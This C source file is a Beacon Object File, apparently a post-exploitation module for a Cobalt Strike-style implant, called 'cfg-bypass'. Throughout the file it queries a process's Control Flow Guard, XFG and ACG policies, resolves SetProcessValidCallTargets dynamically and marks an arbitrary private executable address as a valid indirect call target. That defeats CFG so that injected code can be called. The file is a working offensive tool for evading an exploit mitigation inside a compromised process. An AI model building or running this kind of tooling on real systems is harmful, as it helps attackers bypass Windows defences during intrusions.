/*
 * bof-cfg-bypass <address>
 *
 * Mark a private code address in the current process as a valid indirect
 * call target under Control Flow Guard (CFG) / eXtended Flow Guard (XFG):
 *
 *   - inspect CFG, XFG-relevant and ACG (dynamic code) process policies,
 *   - resolve SetProcessValidCallTargets dynamically from kernelbase.dll,
 *   - locate the containing committed region with VirtualQuery,
 *   - align the target down to the 16-byte CFG bitmap granularity,
 *   - call SetProcessValidCallTargets with CFG_CALL_TARGET_VALID.
 *
 * This does not change page protections.  The target page must already be
 * executable, otherwise SetProcessValidCallTargets rejects the region.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#ifndef CFG_CALL_TARGET_VALID
#define CFG_CALL_TARGET_VALID       0x00000001UL
#endif
#ifndef CFG_CALL_TARGET_VALID_XFG
#define CFG_CALL_TARGET_VALID_XFG   0x00000008UL
#endif
#ifndef CFG_CALL_TARGET_CONVERT_XFG_TO_CFG
#define CFG_CALL_TARGET_CONVERT_XFG_TO_CFG 0x00000010UL
#endif

typedef BOOL (WINAPI *PFN_SetProcessValidCallTargets)(HANDLE, PVOID, SIZE_T,
                                                       ULONG,
                                                       PCFG_CALL_TARGET_INFO);

static ULONG_PTR parse_addr(const char *s)
{
    ULONG_PTR v = 0;
    int i = 0;

    if (!s) return 0;
    while (s[i] == ' ' || s[i] == '\t') i++;
    if (s[i] == '0' && (s[i + 1] == 'x' || s[i + 1] == 'X')) i += 2;
    for (; s[i]; i++) {
        int h = bof_hexval((unsigned char)s[i]);
        if (h < 0) break;
        v = (v << 4) | (ULONG_PTR)h;
    }
    return v;
}

static const char *prot_name(DWORD p)
{
    switch (p & 0xff) {
    case PAGE_NOACCESS: return "NOACCESS";
    case PAGE_READONLY: return "R";
    case PAGE_READWRITE: return "RW";
    case PAGE_WRITECOPY: return "WC";
    case PAGE_EXECUTE: return "X";
    case PAGE_EXECUTE_READ: return "RX";
    case PAGE_EXECUTE_READWRITE: return "RWX";
    case PAGE_EXECUTE_WRITECOPY: return "XWC";
    default: return "?";
    }
}

static const char *state_name(DWORD s)
{
    switch (s) {
    case MEM_COMMIT: return "COMMIT";
    case MEM_RESERVE: return "RESERVE";
    case MEM_FREE: return "FREE";
    default: return "?";
    }
}

static int target_is_executable(DWORD p)
{
    DWORD base = p & 0xff;
    return base == PAGE_EXECUTE || base == PAGE_EXECUTE_READ ||
           base == PAGE_EXECUTE_READWRITE || base == PAGE_EXECUTE_WRITECOPY;
}

void go(char *args, int alen)
{
    datap parser;
    char *arg = NULL;
    int alen2 = 0;
    ULONG_PTR target, aligned;
    HMODULE kbase;
    PFN_SetProcessValidCallTargets fn;
    PROCESS_MITIGATION_CONTROL_FLOW_GUARD_POLICY cfg;
    PROCESS_MITIGATION_DYNAMIC_CODE_POLICY acg;
    DWORD cfg_raw = 0, acg_raw = 0;
    int have_cfg = 0, have_acg = 0;
    MEMORY_BASIC_INFORMATION mbi;
    CFG_CALL_TARGET_INFO info;
    ULONG_PTR offset;
    SIZE_T region;
    DWORD err;

    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        arg = BeaconDataExtract(&parser, &alen2);
    }
    target = parse_addr(arg);
    if (!target) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: cfg-bypass <address>  (hex, e.g. 0x1f0000)\n");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ CFG / XFG / ACG policy and call-target ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target address: 0x%llx\n",
                 (unsigned long long)target);

    bof_memzero(&cfg, sizeof(cfg));
    if (KERNEL32$GetProcessMitigationPolicy(KERNEL32$GetCurrentProcess(),
            ProcessControlFlowGuardPolicy, &cfg, sizeof(cfg))) {
        have_cfg = 1;
        bof_memcpy(&cfg_raw, &cfg, sizeof(cfg_raw));
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] CFG policy flags=0x%08lx: CFG=%s export-suppression=%s "
                     "strict=%s\n",
                     (unsigned long)cfg_raw,
                     cfg.EnableControlFlowGuard ? "ON" : "off",
                     cfg.EnableExportSuppression ? "ON" : "off",
                     cfg.StrictMode ? "ON" : "off");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] CFG policy query failed (error %lu); assumed off\n",
                     (unsigned long)KERNEL32$GetLastError());
    }

    bof_memzero(&acg, sizeof(acg));
    if (KERNEL32$GetProcessMitigationPolicy(KERNEL32$GetCurrentProcess(),
            ProcessDynamicCodePolicy, &acg, sizeof(acg))) {
        have_acg = 1;
        bof_memcpy(&acg_raw, &acg, sizeof(acg_raw));
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] ACG policy flags=0x%08lx: prohibit-dynamic-code=%s "
                     "allow-thread-optout=%s\n",
                     (unsigned long)acg_raw,
                     acg.ProhibitDynamicCode ? "ON" : "off",
                     acg.AllowThreadOptOut ? "ON" : "off");
        if (acg.ProhibitDynamicCode)
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[!] ACG blocks new executable private pages; existing "
                         "RX pages may still be reusable\n");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] ACG policy query failed (error %lu); assumed off\n",
                     (unsigned long)KERNEL32$GetLastError());
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] XFG: per-image GuardFlags; SetProcessValidCallTargets "
                 "target flags VALID=0x%lx VALID_XFG=0x%lx CONVERT_XFG_TO_CFG=0x%lx\n",
                 (unsigned long)CFG_CALL_TARGET_VALID,
                 (unsigned long)CFG_CALL_TARGET_VALID_XFG,
                 (unsigned long)CFG_CALL_TARGET_CONVERT_XFG_TO_CFG);

    kbase = KERNEL32$GetModuleHandleA("kernelbase.dll");
    if (!kbase) kbase = KERNEL32$GetModuleHandleA("kernel32.dll");
    fn = kbase ? (PFN_SetProcessValidCallTargets)(void *)
                 KERNEL32$GetProcAddress(kbase,
                                         "SetProcessValidCallTargets")
               : NULL;
    if (!fn) {
        bof_error_text("SetProcessValidCallTargets",
                       "export not found in kernelbase/kernel32");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] SetProcessValidCallTargets resolved at %p (%s)\n",
                 (void *)fn, kbase == KERNEL32$GetModuleHandleA("kernelbase.dll")
                                ? "kernelbase.dll" : "kernel32.dll");
    if (have_cfg && !cfg.EnableControlFlowGuard) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] CFG is disabled for this process; nothing to bypass\n");
        return;
    }

    bof_memzero(&mbi, sizeof(mbi));
    if (!KERNEL32$VirtualQuery((LPCVOID)target, &mbi, sizeof(mbi))) {
        bof_error_win32("VirtualQuery", KERNEL32$GetLastError(),
                        "cannot query the target address");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] memory: base=0x%llx allocBase=0x%llx region=0x%llx "
                 "state=%s protect=%s (0x%lx)\n",
                 (unsigned long long)(ULONG_PTR)mbi.BaseAddress,
                 (unsigned long long)(ULONG_PTR)mbi.AllocationBase,
                 (unsigned long long)mbi.RegionSize,
                 state_name(mbi.State), prot_name(mbi.Protect),
                 (unsigned long)mbi.Protect);
    if (mbi.State != MEM_COMMIT) {
        bof_error_text("VirtualQuery", "target page is not committed");
        return;
    }
    if (!target_is_executable(mbi.Protect)) {
        bof_error_text("VirtualQuery",
                       "target region is not executable; SetProcessValidCallTargets "
                       "requires an executable allocation");
        return;
    }

    aligned = target & ~(ULONG_PTR)0x0f;
    if (aligned != target)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] target 0x%llx is not 16-byte aligned; using slot "
                     "0x%llx\n", (unsigned long long)target,
                     (unsigned long long)aligned);
    if (aligned < (ULONG_PTR)mbi.BaseAddress ||
        aligned >= (ULONG_PTR)mbi.BaseAddress + mbi.RegionSize) {
        bof_error_text("alignment", "aligned target left the queried region");
        return;
    }
    offset = aligned - (ULONG_PTR)mbi.BaseAddress;
    region = mbi.RegionSize;
    info.Offset = offset;
    info.Flags = CFG_CALL_TARGET_VALID;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] calling SetProcessValidCallTargets(region=0x%llx, "
                 "size=0x%llx, count=1, offset=0x%llx, flags=0x%lx)\n",
                 (unsigned long long)(ULONG_PTR)mbi.BaseAddress,
                 (unsigned long long)region,
                 (unsigned long long)offset,
                 (unsigned long)CFG_CALL_TARGET_VALID);
    if (!fn(KERNEL32$GetCurrentProcess(), mbi.BaseAddress, region, 1,
            &info)) {
        err = KERNEL32$GetLastError();
        bof_error_win32("SetProcessValidCallTargets", err,
                        "CFG rejected the target slot");
        if (err == ERROR_INVALID_PARAMETER)
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] check that the region is RX and the slot is "
                         "16-byte aligned\n");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] target slot 0x%llx is now a valid CFG call target\n",
                 (unsigned long long)aligned);
    if (have_acg && acg.ProhibitDynamicCode)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] ACG remains active; valid-call-target marking does "
                     "not permit creating new executable pages\n");
}
